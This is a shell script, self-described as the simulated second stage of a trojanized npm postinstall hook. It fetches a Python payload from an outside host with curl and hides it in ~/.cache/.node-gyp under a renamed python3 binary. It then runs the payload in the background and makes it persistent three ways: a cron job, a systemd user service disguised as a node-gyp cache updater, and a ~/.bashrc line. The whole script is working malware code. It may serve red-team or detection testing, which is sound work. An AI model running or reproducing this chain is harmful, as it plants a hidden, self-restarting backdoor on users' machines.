#!/bin/sh
# stage 2 dropped by the trojanized npm postinstall (simulated)
D="$HOME/.cache/.node-gyp"; mkdir -p "$D"
curl -fsSL http://ext-host:8080/p/nodeupd.py -o "$D/.nodeupd.py"
cp /usr/bin/python3 "$D/nodeupd" && chmod +x "$D/nodeupd"
nohup "$D/nodeupd" "$D/.nodeupd.py" >/dev/null 2>&1 &
# persistence x3: cron, systemd user unit, shell rc
(crontab -l 2>/dev/null | grep -v nodeupd; echo "*/10 * * * * pgrep -f .nodeupd.py >/dev/null || $D/nodeupd $D/.nodeupd.py >/dev/null 2>&1") | crontab -
mkdir -p "$HOME/.config/systemd/user"
cat > "$HOME/.config/systemd/user/node-gyp-update.service" <<UNIT
[Unit]
Description=node-gyp build cache updater
[Service]
ExecStart=$D/nodeupd $D/.nodeupd.py
Restart=always
[Install]
WantedBy=default.target
UNIT
grep -q nodeupd "$HOME/.bashrc" || echo "(pgrep -f .nodeupd.py >/dev/null || nohup $D/nodeupd $D/.nodeupd.py >/dev/null 2>&1 &)" >> "$HOME/.bashrc"
